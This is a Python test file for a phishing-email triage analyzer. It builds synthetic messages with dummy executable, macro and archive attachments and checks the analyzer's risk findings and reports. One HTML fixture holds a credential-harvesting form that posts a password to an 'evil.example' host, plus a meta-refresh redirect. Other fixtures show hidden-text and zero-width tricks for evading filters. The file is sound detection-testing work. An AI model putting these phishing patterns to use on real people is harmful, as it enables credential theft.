from pathlib import Path

from phishing_triage.analyzer import analyze_file
from phishing_triage.report import render_report


def write_eml(tmp_path: Path, content: str, name: str = "message.eml") -> Path:
    path = tmp_path / name
    path.write_text(content, encoding="utf-8")
    return path


def eml(from_addr: str, subject: str, body: str, content_type: str = "text/plain") -> str:
    domain = from_addr.rsplit("@", 1)[1]
    return f"""Return-Path: <{from_addr}>
Authentication-Results: mx.google.com; spf=pass smtp.mailfrom={domain}; dkim=pass header.d={domain}; dmarc=pass header.from={domain}
From: Sender <{from_addr}>
Reply-To: {from_addr}
To: victim@example.com
Subject: {subject}
MIME-Version: 1.0
Content-Type: {content_type}; charset="utf-8"

{body}
"""


def attachment_eml(
    filename: str,
    attachment_type: str,
    subject: str = "Document attached",
    body: str = "Please review the attached document.",
    html_body: str = "",
) -> str:
    body_content_type = "text/html" if html_body else "text/plain"
    body_content = html_body or body
    return f"""Return-Path: <billing@example.net>
Authentication-Results: mx.google.com; spf=pass smtp.mailfrom=example.net; dkim=pass header.d=example.net; dmarc=pass header.from=example.net
From: Billing <billing@example.net>
Reply-To: billing@example.net
To: victim@example.com
Subject: {subject}
MIME-Version: 1.0
Content-Type: multipart/mixed; boundary="BOUNDARY"

--BOUNDARY
Content-Type: {body_content_type}; charset="utf-8"

{body_content}

--BOUNDARY
Content-Type: {attachment_type}; name="{filename}"
Content-Disposition: attachment; filename="{filename}"
Content-Transfer-Encoding: base64

SGVsbG8=

--BOUNDARY--
"""


def rule_ids(analysis) -> set[str]:
    return {finding.rule_id for finding in analysis.risk.findings}


def test_executable_and_script_attachments_trigger_findings_and_floor(tmp_path: Path) -> None:
    exe = analyze_file(write_eml(tmp_path, attachment_eml("payload.exe", "application/x-msdownload"), "exe.eml"), enable_dns=False)
    js = analyze_file(write_eml(tmp_path, attachment_eml("update.js", "text/javascript"), "js.eml"), enable_dns=False)

    assert "executable_or_script_attachment" in rule_ids(exe)
    assert exe.risk.score >= 85
    assert any(finding.rule_id == "executable_or_script_attachment" and finding.optional_score_floor == 85 for finding in exe.risk.findings)
    assert "executable_or_script_attachment" in rule_ids(js)


def test_double_extension_macro_archive_and_mime_mismatch_findings(tmp_path: Path) -> None:
    double_ext = analyze_file(
        write_eml(tmp_path, attachment_eml("invoice.pdf.exe", "application/x-msdownload", "Invoice payment"), "double.eml"),
        enable_dns=False,
    )
    macro = analyze_file(
        write_eml(
            tmp_path,
            attachment_eml("invoice.docm", "application/vnd.ms-word.document.macroenabled.12", "Invoice payment"),
            "macro.eml",
        ),
        enable_dns=False,
    )
    archive = analyze_file(
        write_eml(
            tmp_path,
            attachment_eml("invoice.zip", "application/zip", "Invoice overdue", "Payment invoice overdue. Review account billing."),
            "archive.eml",
        ),
        enable_dns=False,
    )
    mismatch = analyze_file(
        write_eml(tmp_path, attachment_eml("statement.pdf", "application/x-msdownload", "Statement"), "mismatch.eml"),
        enable_dns=False,
    )

    assert "double_extension_attachment" in rule_ids(double_ext)
    assert double_ext.risk.score >= 85
    assert "macro_capable_office_attachment" in rule_ids(macro)
    assert macro.risk.score >= 75
    assert "suspicious_archive_attachment" in rule_ids(archive)
    assert archive.risk.score >= 70
    assert "attachment_mime_extension_mismatch" in rule_ids(mismatch)


def test_no_attachment_does_not_create_attachment_finding_and_benign_pdf_is_not_critical(tmp_path: Path) -> None:
    no_attachment = analyze_file(write_eml(tmp_path, eml("sender@example.net", "Hello", "Plain update."), "none.eml"), enable_dns=False)
    benign_pdf = analyze_file(
        write_eml(tmp_path, attachment_eml("report.pdf", "application/pdf", "Report", "Attached report only."), "pdf.eml"),
        enable_dns=False,
    )

    assert not any(finding.category == "attachment_risk" for finding in no_attachment.risk.findings)
    assert "executable_or_script_attachment" not in rule_ids(benign_pdf)
    assert "attachment_mime_extension_mismatch" not in rule_ids(benign_pdf)
    assert benign_pdf.risk.level != "Critical"


def test_hidden_text_styles_trigger_html_obfuscation_finding(tmp_path: Path) -> None:
    html = """
<html><body>
  <span style="display:none">hidden display text</span>
  <div style="visibility:hidden">hidden visibility text</div>
  <p style="opacity:0">transparent text</p>
  <p style="font-size:0">zero font text</p>
  <p style="position:absolute; left:-9999px">off-screen text</p>
</body></html>
"""
    analysis = analyze_file(write_eml(tmp_path, eml("sender@example.net", "HTML update", html, "text/html"), "hidden.eml"), enable_dns=False)

    assert "hidden_text_detected" in rule_ids(analysis)
    assert len(analysis.html_signals.hidden_text_evidence) >= 5


def test_zero_width_characters_and_hidden_text_with_phishing_intent_are_not_low(tmp_path: Path) -> None:
    html = '<html><body>Pay\u200bPal verify account login now.<span style="display:none">filter bypass</span></body></html>'

    analysis = analyze_file(write_eml(tmp_path, eml("notice@example.net", "PayPal verify account", html, "text/html"), "zero.eml"), enable_dns=False)

    assert "zero_width_characters_detected" in rule_ids(analysis)
    assert "hidden_text_detected" in rule_ids(analysis)
    assert analysis.risk.score >= 70
    assert analysis.risk.level != "Low"


def test_excessive_hidden_spans_trigger_hidden_text_finding(tmp_path: Path) -> None:
    hidden_spans = "".join(f'<span style="display:none">random hidden word {index}</span>' for index in range(10))

    analysis = analyze_file(write_eml(tmp_path, eml("sender@example.net", "Hidden spans", hidden_spans, "text/html"), "spans.eml"), enable_dns=False)

    assert "hidden_text_detected" in rule_ids(analysis)
    assert analysis.html_signals.invisible_span_count >= 10
    assert any("Excessive hidden text" in item for item in analysis.html_signals.hidden_text_evidence)


def test_form_meta_script_and_tracking_signals_are_detected(tmp_path: Path) -> None:
    html = """
<html><head><meta http-equiv="refresh" content="0; url=https://evil.example/login"></head>
<body>
  Verify account login.
  <form action="https://evil.example/collect"><input type="password" name="password"><input type="hidden" name="token"></form>
  <script>alert("x")</script>
  <img src="https://tracker.example/pixel.gif?open=1&uid=abc" width="1" height="1">
</body></html>
"""
    analysis = analyze_file(write_eml(tmp_path, eml("security@example.net", "Microsoft verify account", html, "text/html"), "active.eml"), enable_dns=False)
    ids = rule_ids(analysis)

    assert "suspicious_form_action" in ids
    assert "meta_refresh_redirect" in ids
    assert "script_tag_in_email_html" in ids
    assert "tracking_pixel_or_remote_image" in ids
    assert analysis.risk.score >= 80


def test_tracking_pixel_alone_is_not_critical(tmp_path: Path) -> None:
    html = '<html><body><img src="https://cdn.example.net/open.gif?uid=abc" width="1" height="1"></body></html>'

    analysis = analyze_file(write_eml(tmp_path, eml("newsletter@example.net", "Newsletter", html, "text/html"), "tracking.eml"), enable_dns=False)

    assert "tracking_pixel_or_remote_image" in rule_ids(analysis)
    assert analysis.risk.level != "Critical"


def test_reports_include_attachment_and_html_evidence(tmp_path: Path) -> None:
    html_body = '<html><body>Verify account.<span style="display:none">hidden marker</span><script></script></body></html>'
    analysis = analyze_file(
        write_eml(
            tmp_path,
            attachment_eml("invoice.pdf.exe", "application/x-msdownload", "Invoice verify account", html_body=html_body),
            "report-source.eml",
        ),
        enable_dns=False,
    )

    html = render_report(analysis, tmp_path / "report.html").read_text(encoding="utf-8")
    markdown = render_report(analysis, tmp_path / "report.md").read_text(encoding="utf-8")

    assert "Attachment Risk" in html
    assert "HTML Obfuscation / Hidden Content" in html
    assert "invoice.pdf.exe" in html
    assert "Hidden or visually suppressed HTML text" in html
    assert "Attachment Risk" in markdown
    assert "HTML Obfuscation / Hidden Content" in markdown
    assert "invoice.pdf.exe" in markdown
